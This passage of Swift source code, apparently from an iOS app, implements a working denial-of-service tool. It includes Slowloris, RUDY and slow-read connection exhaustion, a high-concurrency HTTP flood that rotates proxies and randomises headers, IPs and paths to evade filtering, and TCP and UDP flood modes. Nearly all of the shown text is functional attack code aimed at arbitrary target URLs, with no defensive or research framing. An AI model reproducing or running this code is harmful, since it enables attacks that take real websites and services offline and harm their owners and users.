        DispatchQueue.global().asyncAfter(deadline: .now() + Swift.max(0, deadline.timeIntervalSinceNow)) {
            conn.cancel()
            self.cleanup(id: id)
        }
    }

    private func sendInitial(conn: NWConnection, id: UUID) {
        switch variant {
        case .classic: sendClassic(conn: conn, id: id)
        case .rudy: sendRudy(conn: conn, id: id)
        case .slowRead: sendSlowRead(conn: conn, id: id)
        }
    }

    private func sendClassic(conn: NWConnection, id: UUID) {
        let req = "GET /\(UUID().uuidString.prefix(10)) HTTP/1.1\r\n" +
                  "Host: \(host)\r\n" +
                  "User-Agent: \(RandomUA.next().ua)\r\n" +
                  "Accept: \(RandomAccept.next())\r\n" +
                  "Accept-Language: \(RandomLang.next())\r\n" +
                  "X-Forwarded-For: \(RandomIPS.next())\r\n"
        conn.send(content: req.data(using: .utf8), completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            self.dripHeader(conn: conn, id: id)
        })
    }

    private func dripHeader(conn: NWConnection, id: UUID) {
        guard active, Date() < deadline else { conn.cancel(); cleanup(id: id); return }
        let pad = "X-Pad-\(Int.random(in: 0..<9999)): \(String(repeating: "a", count: Int.random(in: 200...800)))\r\n"
        conn.send(content: pad.data(using: .utf8), completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            DispatchQueue.global().asyncAfter(deadline: .now() + self.keepAlive) {
                self.dripHeader(conn: conn, id: id)
            }
        })
    }

    private func sendRudy(conn: NWConnection, id: UUID) {
        let cl = 10_000_000
        let head = "POST /\(UUID().uuidString.prefix(10)) HTTP/1.1\r\n" +
                   "Host: \(host)\r\n" +
                   "User-Agent: \(RandomUA.next().ua)\r\n" +
                   "Content-Type: application/x-www-form-urlencoded\r\n" +
                   "Content-Length: \(cl)\r\n" +
                   "Connection: keep-alive\r\n\r\n"
        conn.send(content: head.data(using: .utf8), completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            self.dripBody(conn: conn, id: id)
        })
    }

    private func dripBody(conn: NWConnection, id: UUID) {
        guard active, Date() < deadline else { conn.cancel(); cleanup(id: id); return }
        let byte = Data([UInt8(ascii: "a")])
        conn.send(content: byte, completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            DispatchQueue.global().asyncAfter(deadline: .now() + self.keepAlive) {
                self.dripBody(conn: conn, id: id)
            }
        })
    }

    private func sendSlowRead(conn: NWConnection, id: UUID) {
        let req = "GET /\(UUID().uuidString.prefix(10)) HTTP/1.1\r\n" +
                  "Host: \(host)\r\n" +
                  "User-Agent: \(RandomUA.next().ua)\r\n" +
                  "Accept: */*\r\n" +
                  "Connection: keep-alive\r\n\r\n"
        conn.send(content: req.data(using: .utf8), completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            self.readTiny(conn: conn, id: id)
        })
    }

    private func readTiny(conn: NWConnection, id: UUID) {
        guard active, Date() < deadline else { conn.cancel(); cleanup(id: id); return }
        conn.receive(minimumIncompleteLength: 1, maximumLength: 1) { [weak self] _, _, isComplete, err in
            guard let self else { return }
            if isComplete || err != nil {
                conn.cancel(); self.cleanup(id: id)
                if self.active, Date() < self.deadline { self.openOne() }
                return
            }
            DispatchQueue.global().asyncAfter(deadline: .now() + self.keepAlive) {
                self.readTiny(conn: conn, id: id)
            }
        }
    }

    private func cleanup(id: UUID) {
        lock.lock(); connections.removeValue(forKey: id); lock.unlock()
    }
}

// MARK: - Attack context

final class AttackContext {
    let limiter: ConcurrencyLimiter
    let bucket: TokenBucket?
    let sessionCache: SessionCache
    let pool: ProxyPool
    let baseConfig: URLSessionConfiguration
    let targets: [URL]
    let paths: [String]
    let rotateMethods: [String]
    let randomizeHeaders: Bool
    let randomizePath: Bool
    let useAdaptive: Bool
    let skipBody: Bool
    let retryMax: Int
    let autoStopThreshold: Int
    let autoRecovery: Bool
    let deadline: Date
    let warmupUntil: Date
    let finalConcurrency: Int
    let logRing: LogRing
    let latency: LatencyWindow
    private let cLock = NSLock()
    private var sentC = 0, okC = 0, failC = 0, bytesC = 0
    private var consecutive = 0
    private var recentOK = 0, recentTotal = 0
    private var errorsC: [DDoSErrorKind: Int] = [:]
    private var stopFlag = false
    private let onStop: @Sendable () -> Void

    init(limiter: ConcurrencyLimiter, bucket: TokenBucket?,
         sessionCache: SessionCache, pool: ProxyPool,
         baseConfig: URLSessionConfiguration, targets: [URL],
         paths: [String], rotateMethods: [String],
         randomizeHeaders: Bool, randomizePath: Bool, useAdaptive: Bool,
         skipBody: Bool, retryMax: Int, autoStopThreshold: Int,
         autoRecovery: Bool,
         deadline: Date, warmupUntil: Date, finalConcurrency: Int,
         logRing: LogRing, latency: LatencyWindow,
         onStop: @escaping @Sendable () -> Void) {
        self.limiter = limiter; self.bucket = bucket
        self.sessionCache = sessionCache; self.pool = pool
        self.baseConfig = baseConfig; self.targets = targets
        self.paths = paths; self.rotateMethods = rotateMethods
        self.randomizeHeaders = randomizeHeaders; self.randomizePath = randomizePath
        self.useAdaptive = useAdaptive; self.skipBody = skipBody; self.retryMax = retryMax
        self.autoStopThreshold = autoStopThreshold
        self.autoRecovery = autoRecovery
        self.deadline = deadline; self.warmupUntil = warmupUntil
        self.finalConcurrency = finalConcurrency
        self.logRing = logRing; self.latency = latency; self.onStop = onStop
    }

    func markStop() { cLock.lock(); stopFlag = true; cLock.unlock() }

    func snapshot() -> (sent: Int, ok: Int, fail: Int, bytes: Int, errors: [DDoSErrorKind: Int]) {
        cLock.lock(); defer { cLock.unlock() }
        return (sentC, okC, failC, bytesC, errorsC)
    }

    func record(_ log: LogEntry, ok: Bool, bytes: Int, ms: Int, err: DDoSErrorKind?) {
        cLock.lock()
        let skip = stopFlag
        var triggerStop = false
        if !skip {
            sentC += 1
            if ok { okC += 1; consecutive = 0 }
            else {
                failC += 1; consecutive += 1
                if autoStopThreshold > 0, consecutive >= autoStopThreshold { triggerStop = true }
            }
            bytesC += bytes
            if let err { errorsC[err, default: 0] += 1 }
            recentTotal += 1
            if ok { recentOK += 1 }
            if autoRecovery, recentTotal >= 1000 {
                let rate = Double(recentOK) / Double(recentTotal)
                if rate >= 0.95 { triggerStop = true }
                recentOK = 0; recentTotal = 0
            }
        }
        cLock.unlock()
        latency.add(ms)
        if !skip { logRing.append(log) }
        if triggerStop { onStop() }
    }
}

// MARK: - Engine

@MainActor
final class DDoSEngine: ObservableObject {
    @Published private(set) var stats = DDoSStats()
    @Published private(set) var running = false
    @Published private(set) var errors: [DDoSErrorKind: Int] = [:]
    @Published private(set) var logs: [LogEntry] = []
    @Published private(set) var series: [(Date, Double, Double)] = []
    @Published private(set) var slowlorisActive: Int = 0
    @Published private(set) var warmupPhase: Bool = false
    @Published private(set) var activeConnections: Int = 0

    private var workers: [Task<Void, Never>] = []
    private var ticker: Task<Void, Never>?
    private weak var store: ProxyStore?
    private var ctx: AttackContext?
    private var logRing = LogRing(cap: 300)
    private var latency = LatencyWindow(cap: 10_000)
    private var timeSeries = TimeSeries(cap: 360)
    private var publishLogs = false
    private var slowloris: SlowlorisEngine?
    private var mode: AttackMode = .httpFlood
    private var primaryTarget = ""
    private var startedAt = Date()
    private var idlePrev = false
    private var tcpEngine: TCPFloodEngine?
    private var udpEngine: UDPFloodEngine?
    private var bgObserver: NSObjectProtocol?

    func attach(store: ProxyStore) { self.store = store }
    func setPublishLogs(_ v: Bool) { publishLogs = v; if v { logs = logRing.snapshot() } }
    func clearLogs() { logRing.clear(); logs = [] }

    struct Options {
        var mode: AttackMode = .httpFlood
        var targets: [URL]
        var method: String
        var headers: [String: String]
        var body: Data?
        var concurrency: Int
        var duration: TimeInterval
        var warmupSeconds: Double = 0
        var randomizePath: Bool = true
        var adaptiveConcurrency: Bool = true
        var rateLimitRPS: Double = 0
        var autoStopAfterFailures: Int = 0
        var autoRecovery: Bool = false
        var rotateMethods: [String] = []
        var randomizeHeaderValues: Bool = true
        var skipBody: Bool = true
        var retryMax: Int = 2
        var pathWordlist: [String] = []
        var slowlorisCount: Int = 200
        var slowlorisKeepAlive: TimeInterval = 10
        var tcpPort: UInt16 = 80
        var tcpPayloadSize: Int = 64
        var udpPort: UInt16 = 53
        var udpPayloadSize: Int = 512
        var udpPPS: Double = 0
    }

    func start(options o: Options) {
        guard !running else { return }
        guard !o.targets.isEmpty else { return }
        if let b = o.body, b.count > 1_048_576 { return }

        running = true
        mode = o.mode
        primaryTarget = o.targets.first?.absoluteString ?? "?"
        startedAt = Date()
        logs = []; logRing.clear(); latency.clear(); timeSeries.clear()
        series = []; errors = [:]
        stats = DDoSStats(startedAt: Date())
        warmupPhase = o.warmupSeconds > 0
        idlePrev = UIApplication.shared.isIdleTimerDisabled
        UIApplication.shared.isIdleTimerDisabled = true

        bgObserver = NotificationCenter.default.addObserver(
            forName: UIApplication.didEnterBackgroundNotification,
            object: nil, queue: .main) { [weak self] _ in
                Task { @MainActor in self?.finish() }
        }

        switch o.mode {
        case .slowloris, .rudy, .slowRead: startSlow(o: o)
        case .tcpFlood: startTCP(o: o)
        case .udpFlood: startUDP(o: o)
        case .httpFlood: startFlood(o: o)
        }

        ticker = Task { [weak self] in
            guard let self else { return }
            let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
            while Date() < deadline {
                try? await Task.sleep(nanoseconds: 500_000_000)
                if Task.isCancelled { break }
                await MainActor.run { self.tick() }
                let alive = await self.running
                if !alive { break }
            }
            await MainActor.run { self.finish() }
        }
    }

    private func startFlood(o: Options) {
        let initial = Swift.max(1, Swift.min(o.concurrency, 2048))
        let limiter = ConcurrencyLimiter(initial: initial, maxTarget: 2048)
        if o.warmupSeconds > 0 { limiter.setTarget(1) }
        let bucket = o.rateLimitRPS > 0 ? TokenBucket(rate: o.rateLimitRPS) : nil
        let sc = SessionCache(cap: Swift.max(512, initial * 2))
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        let warmupUntil = Date().addingTimeInterval(Swift.max(0.0, o.warmupSeconds))

        for t in o.targets { preResolve(t.host ?? "") }

        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 12
        cfg.timeoutIntervalForResource = 20
        cfg.requestCachePolicy = .reloadIgnoringLocalCacheData
        cfg.httpShouldSetCookies = false
        cfg.httpCookieAcceptPolicy = .never
        cfg.waitsForConnectivity = false
        cfg.httpMaximumConnectionsPerHost = Swift.max(512, initial)
        cfg.httpShouldUsePipelining = true
        cfg.httpAdditionalHeaders = o.headers
        cfg.tlsMinimumSupportedProtocolVersion = .TLSv12
        cfg.multipathServiceType = .disabled

        let pool = store?.pool ?? ProxyPool()
        let paths = o.pathWordlist.map(Self.sanitizePath).compactMap { $0 }
        let rMethods = o.rotateMethods.map { $0.uppercased() }

        let ctx = AttackContext(
            limiter: limiter, bucket: bucket, sessionCache: sc, pool: pool,
            baseConfig: cfg, targets: o.targets,
            paths: paths.isEmpty ? ["/"] : paths, rotateMethods: rMethods,
            randomizeHeaders: o.randomizeHeaderValues, randomizePath: o.randomizePath,
            useAdaptive: o.adaptiveConcurrency, skipBody: o.skipBody,
            retryMax: Swift.max(0, Swift.min(o.retryMax, 5)),
            autoStopThreshold: o.autoStopAfterFailures,
            autoRecovery: o.autoRecovery,
            deadline: deadline, warmupUntil: warmupUntil,
            finalConcurrency: o.concurrency,
            logRing: logRing, latency: latency,
            onStop: { [weak self] in Task { @MainActor in self?.finish() } })
        self.ctx = ctx

        let method = o.method.uppercased()
        let allowBody = !(method == "GET" || method == "HEAD")
        let bodyData = allowBody ? o.body : nil
        let headers = o.headers

        let dispatcherCount = Swift.max(64, Swift.min(initial * 2, 1024))
        for _ in 0..<dispatcherCount {
            let t = Task.detached(priority: .high) { [ctx] in
                await DDoSEngine.dispatcherLoop(ctx: ctx, method: method,
                                                headers: headers, body: bodyData)
            }
            workers.append(t)
        }
    }

    private func startSlow(o: Options) {
        guard let target = o.targets.first, let host = target.host else { return }
        let isTLS = target.scheme?.lowercased() == "https"
        let defaultPort = isTLS ? 443 : 80
        let rawPort = target.port ?? defaultPort
        let port: UInt16 = (rawPort >= 1 && rawPort <= 65535) ? UInt16(rawPort) : UInt16(defaultPort)
        let variant: SlowlorisEngine.Variant
        switch mode {
        case .rudy: variant = .rudy
        case .slowRead: variant = .slowRead
        default: variant = .classic
        }
        let sl = SlowlorisEngine()
        slowloris = sl
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        sl.start(host: host, port: port,
                 count: Swift.max(1, Swift.min(o.slowlorisCount, 2000)),
                 keepAlive: Swift.max(1.0, o.slowlorisKeepAlive),
                 deadline: deadline, tls: isTLS, variant: variant)
    }

    private func startTCP(o: Options) {
        guard let target = o.targets.first, let host = target.host else { return }
        let engine = TCPFloodEngine()
        tcpEngine = engine
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        engine.start(host: host, port: o.tcpPort,
                     concurrency: Swift.max(1, Swift.min(o.concurrency, 2048)),
                     payloadSize: Swift.max(1, Swift.min(o.tcpPayloadSize, 65535)),
                     deadline: deadline, logRing: logRing, latency: latency,
                     onRecord: { [weak self] ok, bytes, ms, err in
                         Task { @MainActor in
                             self?.handleRawRecord(ok: ok, bytes: bytes, ms: ms, err: err)
                         }
                     })
    }

    private func startUDP(o: Options) {
        guard let target = o.targets.first, let host = target.host else { return }
        let engine = UDPFloodEngine()
        udpEngine = engine
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        engine.start(host: host, port: o.udpPort,
                     concurrency: Swift.max(1, Swift.min(o.concurrency, 2048)),
                     payloadSize: Swift.max(1, Swift.min(o.udpPayloadSize, 65000)),
                     pps: o.udpPPS, deadline: deadline,
                     logRing: logRing, latency: latency,
                     onRecord: { [weak self] ok, bytes, ms, err in
                         Task { @MainActor in
                             self?.handleRawRecord(ok: ok, bytes: bytes, ms: ms, err: err)
                         }
                     })
    }

    private func handleRawRecord(ok: Bool, bytes: Int, ms: Int, err: DDoSErrorKind?) {
        ctx?.record(
            LogEntry(ts: Date(), method: mode == .tcpFlood ? "TCP" : "UDP",
                     path: primaryTarget, proxy: "-", status: ok ? 200 : 0,
                     ms: ms, bytes: bytes, error: err?.rawValue, httpVersion: nil),
            ok: ok, bytes: bytes, ms: ms, err: err)
    }

    func stop() { finish() }

    private func finish() {
        guard running else { return }
        running = false
        if let bg = bgObserver {
            NotificationCenter.default.removeObserver(bg); bgObserver = nil
        }
        ctx?.markStop()
        workers.forEach { $0.cancel() }
        workers.removeAll()
        ticker?.cancel(); ticker = nil
        slowloris?.stop(); slowloris = nil
        tcpEngine?.stop(); tcpEngine = nil
        udpEngine?.stop(); udpEngine = nil
        warmupPhase = false
        UIApplication.shared.isIdleTimerDisabled = idlePrev
        ctx?.sessionCache.invalidateAll()
        tick()
    }

    private func tick() {
        if let ctx {
            let snap = ctx.snapshot()
            let elapsed = Swift.max(0.001, Date().timeIntervalSince(startedAt))
            let pct = latency.snapshot()
            var n = stats
            n.sent = snap.sent; n.success = snap.ok; n.failed = snap.fail; n.bytes = snap.bytes
            n.rps = Double(snap.sent) / elapsed
            n.p50 = pct.p50; n.p95 = pct.p95; n.p99 = pct.p99
            n.avgLatencyMs = pct.avg
            n.currentConcurrency = ctx.limiter.activeCount
            stats = n
            errors = snap.errors

            let errRate = snap.sent > 0 ? Double(snap.fail) / Double(snap.sent) : 0
            timeSeries.add(rps: n.rps, errorRate: errRate)
            series = timeSeries.snapshot()

            if ctx.warmupUntil > Date() {
                warmupPhase = true
                let total = Swift.max(0.001, ctx.warmupUntil.timeIntervalSince(stats.startedAt))
                let t = Swift.max(0.0, Swift.min(1.0, Date().timeIntervalSince(stats.startedAt) / total))
                let eased = t * t * (3 - 2 * t)  // smoothstep
                let target = Int(Double(ctx.finalConcurrency) * eased)
                ctx.limiter.setTarget(Swift.max(1, target))
            } else if warmupPhase {
                warmupPhase = false
                ctx.limiter.setTarget(ctx.finalConcurrency)
            }
        }
        if let sl = slowloris {
            slowlorisActive = sl.connectionCount
            stats.currentConcurrency = sl.connectionCount
        }
        if let tcp = tcpEngine {
            activeConnections = tcp.activeCount
            stats.currentConcurrency = tcp.activeCount
        }
        if let udp = udpEngine {
            activeConnections = udp.activeCount
            stats.currentConcurrency = udp.activeCount
        }
        if publishLogs { logs = logRing.snapshot() }
    }

    func makeReport() -> Data? {
        let snap = ctx?.snapshot() ?? (0, 0, 0, 0, [:])
        let report = SessionReport(
            startedAt: startedAt, endedAt: Date(),
            target: primaryTarget,
            sent: snap.0, success: snap.1, failed: snap.2, bytes: snap.3,
            p50: stats.p50, p95: stats.p95, p99: stats.p99,
            avgRps: stats.rps,
            errors: Dictionary(uniqueKeysWithValues: snap.4.map { ($0.key.rawValue, $0.value) }))
        let enc = JSONEncoder()
        enc.outputFormatting = [.prettyPrinted, .sortedKeys]
        enc.dateEncodingStrategy = .iso8601
        return try? enc.encode(report)
    }

    private func preResolve(_ host: String) {
        guard !host.isEmpty else { return }
        DispatchQueue.global(qos: .utility).async {
            var hints = addrinfo()
            hints.ai_family = AF_UNSPEC
            hints.ai_socktype = SOCK_STREAM
            var result: UnsafeMutablePointer<addrinfo>?
            if getaddrinfo(host, nil, &hints, &result) == 0, let r = result {
                freeaddrinfo(r)
            }
        }
    }

    private nonisolated static func sanitizePath(_ s: String) -> String? {
        var p = s.trimmingCharacters(in: .whitespaces)
        guard !p.isEmpty else { return nil }
        if !p.hasPrefix("/") { p = "/" + p }
        p = p.replacingOccurrences(of: "?", with: "%3F")
             .replacingOccurrences(of: "#", with: "%23")
        return p
    }

    // MARK: Dispatcher + worker

    private nonisolated static func dispatcherLoop(ctx: AttackContext,
                                                   method: String,
                                                   headers: [String: String],
                                                   body: Data?) async {
        var stickyProxy: ProxyConfig? = nil
        var stickyUses = 0
        var stickyFails = 0
        let stickyLimitBase = 15

        while !Task.isCancelled && Date() < ctx.deadline {
            if let b = ctx.bucket {
                if let wait = b.waitTime() {
                    try? await Task.sleep(nanoseconds: UInt64(wait * 1_000_000_000))
                    continue
                }
            }
            guard ctx.limiter.tryAcquire() else {
                try? await Task.sleep(nanoseconds: 5_000_000)
                continue
            }

            guard let baseURL = ctx.targets.randomElement() else {
                ctx.limiter.release(); continue
            }

            let stickyLimit = stickyFails >= 3 ? 3 : stickyLimitBase
            if stickyProxy == nil || stickyUses >= stickyLimit {
                stickyProxy = ctx.pool.next()
                stickyUses = 0; stickyFails = 0
            }
            let proxy = stickyProxy
            if let proxy { ctx.pool.markInFlight(proxy) }
            stickyUses += 1

            let key = (proxy?.maskedDisplay ?? "direct") + "|" + (ctx.skipBody ? "s" : "f")
            let chosenMethod: String
            if !ctx.rotateMethods.isEmpty {
                chosenMethod = ctx.rotateMethods.randomElement() ?? method
            } else { chosenMethod = method }

            var h = headers
            if ctx.randomizeHeaders {
                let prof = RandomUA.next()
                h["User-Agent"] = prof.ua
                if prof.sendsCH {
                    if let v = prof.chUa { h["Sec-CH-UA"] = v }
                    if let v = prof.chPlatform { h["Sec-CH-UA-Platform"] = v }
                    if let v = prof.chMobile { h["Sec-CH-UA-Mobile"] = v }
                    if let v = prof.chFullVersionList { h["Sec-CH-UA-Full-Version-List"] = v }
                } else {
                    h.removeValue(forKey: "Sec-CH-UA")
                    h.removeValue(forKey: "Sec-CH-UA-Platform")
                    h.removeValue(forKey: "Sec-CH-UA-Mobile")
                    h.removeValue(forKey: "Sec-CH-UA-Full-Version-List")
                }
                h["Accept"] = RandomAccept.next()
                h["Accept-Language"] = RandomLang.next()
                h["Accept-Encoding"] = RandomAcceptEncoding.next()
                h["Priority"] = RandomPriority.next()
                h["X-Forwarded-For"] = RandomIPS.next()
                h["X-Real-IP"] = RandomIPS.next()
                if let host = baseURL.host { h["X-Forwarded-Host"] = host }
                h["Referer"] = RandomReferer.next()
                h["Cookie"] = RandomCookie.next()
                h["DNT"] = Bool.random() ? "1" : "0"
                h["Connection"] = "keep-alive"
                h["Cache-Control"] = "no-cache"
                h["Pragma"] = "no-cache"
                RandomSecFetch.apply(to: &h)
                if Bool.random() { h["Range"] = "bytes=0-\(Int.random(in: 1...65535))" }
            } else if h["User-Agent"] == nil {
                h["User-Agent"] = RandomUA.next().ua
            }

            var comps = URLComponents(url: baseURL, resolvingAgainstBaseURL: false) ?? URLComponents()
            if comps.path.isEmpty { comps.path = "/" }
            if !ctx.paths.isEmpty, ctx.paths != ["/"], let rp = ctx.paths.randomElement() {
                comps.percentEncodedPath = rp
            }
            if ctx.randomizePath {
                var items = comps.queryItems ?? []
                items.append(URLQueryItem(name: "r", value: String(UUID().uuidString.prefix(12))))
                if Bool.random() {
                    items.append(URLQueryItem(name: "_", value: String(Int.random(in: 1...999_999))))
                }
                comps.queryItems = items
            }
            guard let finalURL = comps.url else {
                if let proxy { ctx.pool.reportFailure(proxy, hard: false) }
                ctx.limiter.release(); continue
            }

            var req = URLRequest(url: finalURL)
            req.httpMethod = chosenMethod
            req.httpBody = body
            req.assumesHTTP3Capable = true
            req.timeoutInterval = 12
            for (k, v) in h { req.setValue(v, forHTTPHeaderField: k) }
            req.setValue("no-store, no-cache", forHTTPHeaderField: "Cache-Control")

            let session = ctx.sessionCache.session(for: key) {
                let c = ctx.baseConfig.copy() as! URLSessionConfiguration
                if let proxy, let dict = proxy.connectionProxyDictionary {
                    c.connectionProxyDictionary = dict
                }
                let delegate = ProxySessionDelegate(credUser: proxy?.username,
                                                    credPass: proxy?.password,
                                                    skipBody: ctx.skipBody)
                return URLSession(configuration: c, delegate: delegate,
                                  delegateQueue: SessionCache.delegateQueue)
            }

            Task.detached(priority: .high) {
                await executeOne(ctx: ctx, req: req, session: session,
                                 proxy: proxy, key: key,
                                 method: chosenMethod, url: finalURL)
            }
        }
    }

    private nonisolated static func executeOne(ctx: AttackContext,
                                               req: URLRequest,
                                               session: URLSession,
                                               proxy: ProxyConfig?,
                                               key: String,
                                               method: String,
                                               url: URL) async {
        var attempt = 0
        var finalCode = 0
        var finalBytes = 0
        var finalMs = 0
        var finalErr: DDoSErrorKind?
        var finalVersion: String?
        var cancelled = false

        while attempt <= ctx.retryMax {
            if Task.isCancelled { cancelled = true; break }
            let tAttempt = Date()
            do {
                let result = try await DDoSEngine.execute(req: req, session: session)
                let ms = Int(Date().timeIntervalSince(tAttempt) * 1000)
                let code = result.response?.statusCode ?? 0
                finalCode = code; finalBytes = result.bytes; finalMs = ms
                finalVersion = result.httpVersion
                if (200...399).contains(code) {
                    finalErr = nil
                    break
                } else if code == 429 {
                    finalErr = .http429
                    if attempt < ctx.retryMax {
                        try? await Task.sleep(nanoseconds: 10_000_000)
                    }
                } else if code >= 500 {
                    finalErr = .http5xx
                    if attempt < ctx.retryMax {
                        try? await Task.sleep(nanoseconds: 10_000_000)
                    }
                } else if code >= 400 {
                    finalErr = .http4xx
                    break
                } else {
                    finalErr = .other
                    break
                }
            } catch {
                if Task.isCancelled { cancelled = true; break }
                let ms = Int(Date().timeIntervalSince(tAttempt) * 1000)
                finalMs = ms; finalCode = 0; finalBytes = 0
                finalErr = classify(error)
                if attempt < ctx.retryMax {
                    try? await Task.sleep(nanoseconds: 10_000_000)
                }
            }
            attempt += 1
        }

        ctx.limiter.release()

        if cancelled {
            if let proxy { ctx.pool.reportFailure(proxy, hard: false) }
            return
        }

        let ok = finalErr == nil && (200...399).contains(finalCode)
        if ok {
            if let proxy { ctx.pool.reportSuccess(proxy, latencyMs: finalMs) }
            if ctx.useAdaptive { ctx.limiter.report(success: true) }
        } else {
            if let proxy {
                let hard = (finalErr == .proxy || finalErr == .timeout || finalErr == .refused)
                ctx.pool.reportFailure(proxy, hard: hard)
            }
            if ctx.useAdaptive { ctx.limiter.report(success: false) }
        }
        ctx.record(LogEntry(ts: Date(), method: method,
                            path: url.path, proxy: key,
                            status: finalCode, ms: finalMs, bytes: finalBytes,
                            error: finalErr?.rawValue, httpVersion: finalVersion),
                   ok: ok, bytes: finalBytes, ms: finalMs, err: finalErr)
    }

    private nonisolated static func execute(req: URLRequest, session: URLSession)
        async throws -> (response: HTTPURLResponse?, bytes: Int, httpVersion: String?) {
        guard let delegate = session.delegate as? ProxySessionDelegate else {
            throw NSError(domain: "Engine", code: -1)
        }
        let task = session.dataTask(with: req)
        return try await withTaskCancellationHandler {
            try await withCheckedThrowingContinuation { cont in
                delegate.register(taskIdentifier: task.taskIdentifier) { resp, bytes, ver, err in
                    if let err {
                        cont.resume(throwing: err)
                    } else {
                        cont.resume(returning: (resp, bytes, ver))
                    }
                }
                task.resume()
            }
        } onCancel: {
            task.cancel()
        }
    }

    private nonisolated static func classify(_ e: Error) -> DDoSErrorKind {
        let ns = e as NSError
        if ns.domain == NSURLErrorDomain {
            switch ns.code {
            case NSURLErrorTimedOut: return .timeout
            case NSURLErrorCannotFindHost, NSURLErrorDNSLookupFailed: return .dns
            case NSURLErrorCannotConnectToHost, NSURLErrorNetworkConnectionLost: return .refused
            case NSURLErrorSecureConnectionFailed, NSURLErrorServerCertificateUntrusted: return .tls
            case NSURLErrorCancelled: return .cancelled
            default: return .other
            }
        }
        return .other
    }
}
